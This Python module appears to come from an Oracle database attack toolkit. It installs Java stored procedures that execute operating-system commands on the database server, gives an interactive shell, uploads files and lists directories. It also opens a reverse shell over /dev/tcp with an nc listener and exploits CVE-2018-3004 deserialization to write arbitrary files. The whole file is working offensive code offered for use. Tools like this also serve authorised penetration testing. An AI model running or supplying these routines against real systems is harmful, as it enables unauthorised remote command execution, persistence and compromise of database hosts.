#!/usr/bin/python
# -*- coding: utf-8 -*-

from OracleDatabase import OracleDatabase
import logging, subprocess
from threading import Thread
from Utils import checkOptionsGivenByTheUser,generateRandomString
from Constants import *

class Java (OracleDatabase):
	'''
	Allow to use Java remotly
	'''
	def __init__(self,args):
		'''
		Constructor
		'''
		logging.debug("Java object created")
		OracleDatabase.__init__(self,args)
		self.SOURCE_OS_COMMAND_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSCommand" AS
  import java.io.*;
  public class OSCommand {
	public static String executeCommand(String command) {
	  final StringBuffer sb = new StringBuffer();
	  try {
		String[] finalCommand;
		if (System.getProperty("os.name").toLowerCase().indexOf("windows") != -1) {
		  // Use the command interpreter from %ComSpec% (its canonical full path), and
		  // fall back to "cmd.exe" (resolved via PATH). Do NOT build the path from
		  // %SystemRoot%: that variable is often null in the Oracle JVM, which produced
		  // "null\system32\cmd.exe" and a silently empty result.
		  String comSpec = System.getenv("ComSpec");
		  if (comSpec == null || comSpec.length() == 0) { comSpec = "cmd.exe"; }
		  finalCommand = new String[]{ comSpec, "/c", command };
		} else { // Linux or Unix
		  finalCommand = new String[]{ "/bin/sh", "-c", command };
		}
		final Process pr = Runtime.getRuntime().exec(finalCommand);
		// Drain stdout and stderr concurrently to avoid pipe-buffer deadlock
		Thread stdoutThread = new Thread(new Runnable() {
		  public void run() {
			try {
			  BufferedReader br = new BufferedReader(new InputStreamReader(pr.getInputStream()));
			  String line;
			  while ((line = br.readLine()) != null) {
				sb.append(line + "\n");
			  }
			  br.close();
			} catch (IOException ioe) {
			  sb.append("IOException stdout: " + ioe.getMessage() + "\n");
			}
		  }
		});
		Thread stderrThread = new Thread(new Runnable() {
		  public void run() {
			try {
			  BufferedReader br = new BufferedReader(new InputStreamReader(pr.getErrorStream()));
			  String line;
			  while ((line = br.readLine()) != null) {
				sb.append("stderr:" + line + "\n");
			  }
			  br.close();
			} catch (IOException ioe) {
			  sb.append("IOException stderr: " + ioe.getMessage() + "\n");
			}
		  }
		});
		stdoutThread.start();
		stderrThread.start();
		stdoutThread.join();
		stderrThread.join();
		pr.waitFor();
	  } catch (Exception ex) {
		sb.append("Exception: " + ex.getMessage());
	  }
	  return sb.toString();
	}
  }"""
		self.SOURCE_OS_COMMAND_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oscmd_raw (p_command IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSCommand.executeCommand (java.lang.String) return java.lang.String';"
		self.SOURCE_OS_COMMAND_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oscmd (p_command IN VARCHAR2) RETURN CLOB AS BEGIN RETURN TO_CLOB(oscmd_raw(p_command)); END;"
		self.SOURCE_OS_COMMAND_EXEC = "select oscmd('{0}') from dual"
		self.SOURCE_DROP_CLASS = "DROP JAVA SOURCE \"OSCommand\""
		self.SOURCE_DROP_OS_COMMAND_RAW = "DROP FUNCTION oscmd_raw"
		self.SOURCE_DROP_OS_COMMAND = "DROP FUNCTION oscmd"
		# List a directory with java.io.File (runs inside the JVM; no OS command / no child process,
		self.SOURCE_LIST_DIR_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSListDir" AS
  import java.io.*;
  public class OSListDir {
	public static String list(String path) {
	  final StringBuffer sb = new StringBuffer();
	  try {
		File dir = new File(path);
		File[] files = dir.listFiles();
		if (files == null) {
		  sb.append("Cannot list (not a directory, does not exist, or not permitted): " + path + "\n");
		} else {
		  // Probe each attribute independently: a SecurityException on one entry (e.g. no write
		  // permission for a low-privileged user) must not abort the whole listing. The name
		  // needs no permission, so every entry is always reported; unknown attributes show "?".
		  for (int i = 0; i < files.length; i++) {
			File f = files[i];
			String type = "?", r = "?", w = "?";
			long len = -1;
			try { type = f.isDirectory() ? "d" : "-"; } catch (Exception e) {}
			try { r = f.canRead() ? "r" : "-"; } catch (Exception e) {}
			try { w = f.canWrite() ? "w" : "-"; } catch (Exception e) {}
			try { len = f.length(); } catch (Exception e) {}
			sb.append(type + r + w + "\t" + len + "\t" + f.getName() + "\n");
		  }
		}
	  } catch (Exception ex) {
		sb.append("Exception: " + ex.getMessage());
	  }
	  return sb.toString();
	}
  }"""
		self.SOURCE_LIST_DIR_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oslsdir_raw (p_path IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSListDir.list (java.lang.String) return java.lang.String';"
		self.SOURCE_LIST_DIR_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oslsdir (p_path IN VARCHAR2) RETURN CLOB AS BEGIN RETURN TO_CLOB(oslsdir_raw(p_path)); END;"
		self.SOURCE_LIST_DIR_EXEC = "select oslsdir('{0}') from dual"
		self.SOURCE_DROP_LIST_DIR_CLASS = "DROP JAVA SOURCE \"OSListDir\""
		self.SOURCE_DROP_LIST_DIR_RAW = "DROP FUNCTION oslsdir_raw"
		self.SOURCE_DROP_LIST_DIR = "DROP FUNCTION oslsdir"
		# Upload a local file with java.io (runs inside the JVM; no OS command). The file is sent in
		# hex-encoded chunks (hex needs no library, so it works from Oracle 11.1's Java 1.5 to 21c).
		# First chunk truncates/creates the remote file (append=false), the rest append.
		self.SOURCE_UPLOAD_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSUploadFile" AS
  import java.io.*;
  public class OSUploadFile {
	public static String append(String path, String hexChunk, int truncateFirst) {
	  try {
		byte[] data = new byte[hexChunk.length()/2];
		for (int i = 0; i < data.length; i++) {
		  data[i] = (byte) Integer.parseInt(hexChunk.substring(2*i, 2*i+2), 16);
		}
		FileOutputStream fos = new FileOutputStream(path, truncateFirst == 0);
		fos.write(data);
		fos.close();
		return "OK";
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
  }"""
		self.SOURCE_UPLOAD_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osupload (p_path IN VARCHAR2, p_hex IN VARCHAR2, p_trunc IN NUMBER) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSUploadFile.append (java.lang.String, java.lang.String, int) return java.lang.String';"
		self.SOURCE_DROP_UPLOAD_CLASS = "DROP JAVA SOURCE \"OSUploadFile\""
		self.SOURCE_DROP_UPLOAD_FUNCTION = "DROP FUNCTION osupload"
		self.LINUX_CMD_ERROR = 'No such file or directory'
		self.JAVA_SESSION_CLEARED = "Java session state cleared"
		
	def allowJavaExectingSh(self):
		'''
		Allows current DB user executing /bin/sh
		'''
		logging.info(f"Trying to allow current db user ({self.args['user']}) executing /bin/sh over java")
		response = self.__execProc__("DBMS_JAVA.GRANT_PERMISSION",options=(self.args['user'].upper(), "SYS:java.io.FilePermission", "/bin/sh", 'execute'))
		if isinstance(response,Exception):
			logging.info("Impossible to allow current DB user {1} executing /bin/sh: {0}".format(self.cleanError(response), self.args['user']))
			return False
		logging.info(f"Allow executing /bin/sh over java for current user done")
		return True

	def createClassAndFunctionToExecOsCmd(self):
		'''
		CREATE AND COMPILE JAVA CLASS and CREATE FUNCTION TO CALL JAVA
		'''
		logging.info("Create and compile the java class")
		if "path-shell" in self.args:
			self.SOURCE_OS_COMMAND_CLASS = self.SOURCE_OS_COMMAND_CLASS.replace('"/bin/sh"','"'+self.args["path-shell"]+'"')
		status = self.__execPLSQL__(self.SOURCE_OS_COMMAND_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		else : 
			logging.info("Create a function to call java 1")
			status = self.__execPLSQL__(self.SOURCE_OS_COMMAND_RAW_CREATE_FUNCTION)
			if isinstance(status,Exception):
				logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
				return status
			logging.info("Create a function to call java 2")
			status = self.__execPLSQL__(self.SOURCE_OS_COMMAND_CREATE_FUNCTION)
			if isinstance(status,Exception):
				logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
				return status
			else : 
				return True
	
	def deleteClassAndFunctionToExecOsCmd(self):
		'''
		Delete the COMPILED JAVA CLASS and delete the CREATED FUNCTIONS
		'''
		logging.info("Delete the PL/SQL function created")
		status = self.__execPLSQL__(self.SOURCE_DROP_OS_COMMAND_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_OS_COMMAND)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		
		logging.info("Delete the java class compiled")
		status = self.__execPLSQL__(self.SOURCE_DROP_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def createClassAndFunctionToListDir(self):
		'''
		CREATE AND COMPILE the OSListDir JAVA CLASS and the functions to call it
		'''
		logging.info("Create and compile the java class to list directories")
		status = self.__execPLSQL__(self.SOURCE_LIST_DIR_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_LIST_DIR_RAW_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_LIST_DIR_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToListDir(self):
		'''
		Delete the OSListDir JAVA CLASS and the created functions
		'''
		logging.info("Delete the PL/SQL functions and java class created for listing")
		status = self.__execPLSQL__(self.SOURCE_DROP_LIST_DIR_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_LIST_DIR)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_LIST_DIR_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def listDirectory(self, path, printResponse=True):
		'''
		List files/folders in a remote directory using java.io.File.
		No OS command is executed (works on Windows and Linux).
		Returns the listing string, '' when empty/not listable, or an Exception.
		'''
		status = self.createClassAndFunctionToListDir()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to list a directory: {0}".format(str(status)))
			return status
		escapedPath = path.replace("'", "''")
		logging.info("List the remote directory: {0}".format(path))
		data = self.__execQuery__(query=self.SOURCE_LIST_DIR_EXEC.format(escapedPath),ld=[])
		result = None
		if isinstance(data,Exception):
			logging.info("Impossible to list the directory: {0}".format(str(data)))
			self.args['print'].badNews("Impossible to list the directory `{0}`: {1}".format(path, self.cleanError(data)))
			result = data
		elif data[0][0] == None:
			self.args['print'].unknownNews("No entries returned for `{0}` (empty, not a directory, or not permitted)".format(path))
			result = ''
		else:
			result = data[0][0].read()
			if printResponse == True:
				self.args['print'].printOSCmdOutput(result)
		self.deleteClassAndFunctionToListDir()
		return result

	def createClassAndFunctionToUpload(self):
		'''
		CREATE AND COMPILE the OSUploadFile JAVA CLASS and the function to call it
		'''
		logging.info("Create and compile the java class to upload files")
		status = self.__execPLSQL__(self.SOURCE_UPLOAD_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_UPLOAD_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToUpload(self):
		'''
		Delete the OSUploadFile JAVA CLASS and the created function
		'''
		logging.info("Delete the PL/SQL function and java class created for upload")
		status = self.__execPLSQL__(self.SOURCE_DROP_UPLOAD_FUNCTION)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_UPLOAD_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def uploadFile(self, localPath, remotePath):
		'''
		Upload a local file to remotePath on the server using java.io (no OS command).
		The file is sent in hex-encoded chunks via bound parameters (callfunc), so there is no
		SQL string-literal length limit. Returns True on success, else False/Exception.
		'''
		try:
			localFile = open(localPath, 'rb')
			content = localFile.read()
			localFile.close()
		except Exception as e:
			self.args['print'].badNews("Impossible to read the local file `{0}`: {1}".format(localPath, str(e)))
			return False
		status = self.createClassAndFunctionToUpload()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to upload a file: {0}".format(str(status)))
			return status
		CHUNK = 16000  # bytes per call => 32000 hex chars, under the 32767 VARCHAR2 limit
		total = len(content)
		ok = True
		cursor = self.args['dbcon'].cursor()
		try:
			offset = 0
			first = True
			# A loop that also handles the empty-file case (one call with an empty chunk)
			while offset < total or first:
				chunk = content[offset:offset+CHUNK]
				hexChunk = chunk.hex()
				truncate = 1 if first else 0
				res = cursor.callfunc('osupload', str, [remotePath, hexChunk, truncate])
				if res is None or (isinstance(res, str) and res.startswith('Exception')):
					ok = False
					self.args['print'].badNews("Upload failed at offset {0}: {1}".format(offset, res))
					break
				offset += CHUNK
				first = False
		except Exception as e:
			ok = False
			self.args['print'].badNews("Impossible to upload the file `{0}`: {1}".format(localPath, self.cleanError(e)))
		finally:
			cursor.close()
		self.deleteClassAndFunctionToUpload()
		if ok == True:
			self.args['print'].goodNews("Uploaded `{0}` ({1} bytes) to `{2}` on the {3} server".format(localPath, total, remotePath, self.args['server']))
		return ok

	def __runOSCmd__ (self, cmd, printResponse=True, retryNb=1):
		'''
		Run a OS command
		defineClassAndFunctionToExecOsCmd() must be run before this one
		return string  (stdout or stderr) or Exception
		'''
		logging.info("Execute the following command system remotly: {0}".format(cmd))
		data = self.__execQuery__(query=self.SOURCE_OS_COMMAND_EXEC.format(cmd),ld=[])
		if isinstance(data,Exception):
			logging.info("Impossible to execute the system command: {0}".format(str(data)))
			if self.JAVA_SESSION_CLEARED in str(data):
				if retryNb == 0 : return data
				logging.info("Run again the OS command...")
				return  self.__runOSCmd__ (cmd=cmd, printResponse=printResponse, retryNb=retryNb-1)
			return data
		if data[0][0] == None :
			logging.warning('The system command returned no output. It may have produced none, or failed (e.g. command not found, or execution not permitted by the Oracle JVM).')
			if printResponse == True :
				self.args['print'].unknownNews("The command returned no output (it may have produced none, or failed to run)")
			return ''
		else : 
			blobAsString = data[0][0].read()
			logging.info('The system command output is: `{0}`...'.format(blobAsString))
			if printResponse == True :
				self.args['print'].printOSCmdOutput(blobAsString)
			return blobAsString

	def execOSCommand(self,cmd, printResponse=True, needCreateClassAndFunction=True, needDeleteClassAndFunction=True):
		'''
		Run a OS command
		'''
		if needCreateClassAndFunction == False :
			data = self.__runOSCmd__ (cmd=cmd, printResponse=printResponse)
		else :
			status = self.createClassAndFunctionToExecOsCmd()
			if status != True:
				self.args['print'].badNews("Impossible to use the JAVA library to execute a system command: {0}".format(str(status)))
				return status
			else:
				data = self.__runOSCmd__ (cmd=cmd,printResponse=printResponse)
				if needDeleteClassAndFunction == True :
					status = self.deleteClassAndFunctionToExecOsCmd()
					if status != True:
						self.args['print'].goodNews("Impossible to delete functions created: {0}".format(self.cleanError(status)))
		if isinstance(data,Exception) == False : return data

	def getInteractiveShell(self):
		'''
		Give an interactive shell to the user
		Return True if Ok, otherwise return False
		'''
		exit, needCreateClassFunctions = False, True
		while exit == False:
			try:
				if needCreateClassFunctions == True :
					status = self.createClassAndFunctionToExecOsCmd()
					if status == False:
						self.args['print'].badNews("Impossible to use the JAVA library to execute a system command: {0}".format(str(status)))
						return False
					needCreateClassFunctions = False
				else :
					cmd = input('{0}$ '.format(self.args['server']))
					output = self.execOSCommand(cmd=cmd ,printResponse=True, needCreateClassAndFunction = False, needDeleteClassAndFunction = False)
			except KeyboardInterrupt:
				status = self.deleteClassAndFunctionToExecOsCmd()
				if status != True:
					self.args['print'].badNews("Impossible to delete functions created: {0}".format(self.cleanError(status)))
				return True
		return False

	def __runListenNC__ (self,port=None):
		'''
		nc listen on the port
		'''
		try :
			subprocess.call("nc -l -v -p {0}".format(port), shell=True)
		except KeyboardInterrupt: pass

	def giveReverseShell(self, localip, localport):
		'''
		Give a reverse tcp shell via nc
		Need upload nc.exe if the remote system is windows
		'''
		if self.remoteSystemIsWindows() == True :
			logging.warn("Java reverse shell is not implement for Windows yet")
		elif self.remoteSystemIsLinux() == True :
			CMD = "exec 5<>/dev/tcp/{0}/{1}; /bin/cat <&5 | while read line; do $line 2>&5 >&5; done".format(localip,localport)
			self.args['print'].goodNews("The reverse shell try to connect to {0}:{1}".format(localip,localport))
			a = Thread(None, self.__runListenNC__, None, (), {'port':localport})
			a.start()
			try :
				self.execOSCommand(cmd=CMD,printResponse=True, needCreateClassAndFunction = True, needDeleteClassAndFunction = True)
			except KeyboardInterrupt: 
				self.args['print'].goodNews("Connection closed")
		else :
			logging.error("The remote server OS ({0}) is unknown".format(self.remoteOS.lower()))
		
	####################################################################################################################
	#						Privilege escalation via CVE-2018-3004
	#
	#	Exploit: http://obtruse.syfrtext.com/2018/07/oracle-privilege-escalation-via.html
	#
	#	"Vulnerability in the Java VM component of Oracle Database Server. 
	#	 Supported versions that are affected are 11.2.0.4, 12.1.0.2,12.2.0.1 and 18.2. 
	#	 Difficult to exploit vulnerability allows low privileged attacker having Create Session, Create Procedure privilege with network access via multiple protocols to compromise Java VM. 
	#	 Successful attacks of this vulnerability can result in unauthorized access to critical data or complete access to all Java VM accessible data. 
	#	 CVSS 3.0 Base Score 5.3 (Confidentiality impacts). CVSS Vector: (CVSS:3.0/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:N/A:N)."
	#
	#   "The Oracle bug for this vulnerability is Bug 27923353, and the patch is for the OJVM system.  
	#	 For this POC, the proper patch is OJVM release update 12.2.0.1.180717 (p27923353_122010_Linux-x86-64.zip)"
	####################################################################################################################
	
	def createOrAppendFileViaCVE_2018_3004(self, data, remoteFilename):
		'''
		Exploit CVE-2018-3004
		write data in remoteFilename on the target
		If file does not exist, it is created.
		Otherwise, data are appended in remoteFilename.
		'''
		CREATE_CLASS_EXPLOIT = """
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "exploitDeserializationJava" AS
import java.io.*;
import java.beans.*;
public class exploitDeserializationJava{
	public static void input(String xml) throws InterruptedException, IOException {   
		XMLDecoder decoder = new XMLDecoder ( new ByteArrayInputStream(xml.getBytes()));
		Object object = decoder.readObject();
		System.out.println(object.toString());
		decoder.close();        
	}
};
		"""
		CREATE_FUNCTION_EXPLOIT ="CREATE OR REPLACE PROCEDURE exploitDeserialization (xmlcode IN VARCHAR2) IS language java name 'exploitDeserializationJava.input(java.lang.String)';"
		EXECUTE_FUNCTION = "BEGIN exploitDeserialization('{0}'); END;"
		XML_CODE = '<java class="java.beans.XMLDecoder" version="1.4.0"><object class="java.io.FileWriter"><string>{0}</string><boolean>True</boolean><void method="write"><string>{1}</string></void><void method="close"/></object></java>' #{0}:Filename on the target, {1}: data to write on the file
		SOURCE_DROP_CLASS = "DROP JAVA SOURCE \"exploitDeserializationJava\""
		SOURCE_DROP_FUNCTION = "DROP PROCEDURE exploitDeserialization"
		
		logging.info("Trying to write {0} in {1} on the target".format(repr(data), remoteFilename))
		logging.info("Create and compile the java class")
		status = self.__execPLSQL__(CREATE_CLASS_EXPLOIT)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		else :
			logging.debug("Java class created")
			logging.info("Create a stored procedure to call java")
			status = self.__execPLSQL__(CREATE_FUNCTION_EXPLOIT)
			if isinstance(status,Exception):
				logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
				return status
			logging.debug("Stored procedure created")
			xmlCode = XML_CODE.format(remoteFilename, data)
			logging.info("Executing the function with the xml code: {0}".format(xmlCode))
			status = self.__execPLSQL__(EXECUTE_FUNCTION.format(xmlCode))
			if isinstance(status, Exception):
				logging.info("Impossible to execute the stored procedure named '{0}': {1}".format(EXECUTE_FUNCTION.format(xmlCode), self.cleanError(status)))
				return status
			logging.info("Delete the PL/SQL PROCEDURE created")
			status = self.__execPLSQL__(SOURCE_DROP_FUNCTION)	
			if isinstance(status,Exception):
				logging.info("Impossible to drop the function: {0}".format(self.cleanError(status)))
			else: 
				logging.info("Delete the java class compiled")
				status = self.__execPLSQL__(SOURCE_DROP_CLASS)
				if isinstance(status,Exception):
					logging.info("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return True

	def testAll (self):
		'''
		Test all functions
		'''
		command = self.__generateRandomString__()
		self.args['print'].subtitle('JAVA library ?')
		logging.info("Try to use JAVA in order to execute the following random command: {0}".format(command))
		status = self.createClassAndFunctionToExecOsCmd()
		if status != True:
			self.args['print'].badNews("KO")
		else:
			data = self.__runOSCmd__ (command,printResponse=False)
			if data == '':
				logging.info("The system command {0} return no error, it's impossible with this random command".format(command))
				self.args['print'].badNews("KO")
			else : 
				self.args['print'].goodNews("OK")
				status = self.deleteClassAndFunctionToExecOsCmd()
				if status != True:
					self.args['print'].info("Impossible to delete functions created: {0}".format(self.cleanError(status)))
				logging.info("The attacker can create a Java Stored Procedure. Perhaps he can exploit CVE-2018-3004 ('Oracle Privilege Escalation via Deserialization')...")
				self.args['print'].subtitle("Bypass built in Oracle JVM security (CVE-2018-3004)?")
				remoteFileName = generateRandomString()
				if self.remoteSystemIsLinux() == True:
					status = self.createOrAppendFileViaCVE_2018_3004(data=generateRandomString(),remoteFilename='/tmp/'+remoteFileName)
				else:
					status = self.createOrAppendFileViaCVE_2018_3004(data=generateRandomString(),remoteFilename='%temp%\\'+remoteFileName)
				if status == True:
					self.args['print'].goodNews("OK")
				else:
					self.args['print'].badNews("KO")
				
def runjavaModule(args):
	'''
	Run the JAVA module
	'''
	status = True
	if checkOptionsGivenByTheUser(args,["test-module", "shell", "reverse-shell", "exec", "ls", "upload", "create-file-CVE-2018-3004"]) == False : return EXIT_MISS_ARGUMENT
	java = Java(args)
	status = java.connection(stopIfError=True)
	if args['test-module'] == True :
		args['print'].title("Test if the DBMSScheduler library can be used")
		status = java.testAll()
	if args['allowShJava'] == True :
		args['print'].title("Trying to allow current db user to execute /bin/sh over Java")
		status = java.allowJavaExectingSh()
	#Option 1: exec
	if args['exec'] != None:
		args['print'].title("Execute the `{0}` on the {1} server".format(args['exec'],args['server']))
		status = java.execOSCommand(cmd=args['exec'],printResponse=True, needCreateClassAndFunction = True, needDeleteClassAndFunction = True)
	#Option 1b: list a directory with java.io.File (no OS command executed)
	if args['ls'] != None:
		args['print'].title("List the directory `{0}` on the {1} server (java.io.File)".format(args['ls'],args['server']))
		status = java.listDirectory(path=args['ls'], printResponse=True)
	#Option 1c: upload a local file with java.io (no OS command executed)
	if args['upload'] != None:
		args['print'].title("Upload `{0}` to `{1}` on the {2} server (java.io)".format(args['upload'][0],args['upload'][1],args['server']))
		status = java.uploadFile(localPath=args['upload'][0], remotePath=args['upload'][1])
	#Option 2: shell
	if args['shell'] == True:
		args['print'].title("Try to give you a pseudo shell to the {0} server".format(args['server']))
		java.getInteractiveShell()
	#Option 3: reverse shell
	if args['reverse-shell'] != None :
		args['print'].title("Try to give you a nc reverse shell from the {0} server".format(args['server']))
		java.giveReverseShell(localip=args['reverse-shell'][0],localport=args['reverse-shell'][1])
	#Option 4: Bypass built in Oracle JVM security through Deserialization (CVE-2018-3004)
	if args['create-file-CVE-2018-3004'] != None :
		args['print'].title("Try to create the file {0} on {1}".format(args['create-file-CVE-2018-3004'][1],args['server']))
		status = java.createOrAppendFileViaCVE_2018_3004(data=args['create-file-CVE-2018-3004'][0], remoteFilename=args['create-file-CVE-2018-3004'][1])
		if isinstance(status,Exception):
			args['print'].badNews("Impossible to create the file {0}: {1}".format(args['create-file-CVE-2018-3004'][1], status))
		elif status==True: 
			args['print'].goodNews("The file {0} has been created on the target with data '{1}'".format(args['create-file-CVE-2018-3004'][1], args['create-file-CVE-2018-3004'][0]))
	java.close()
				

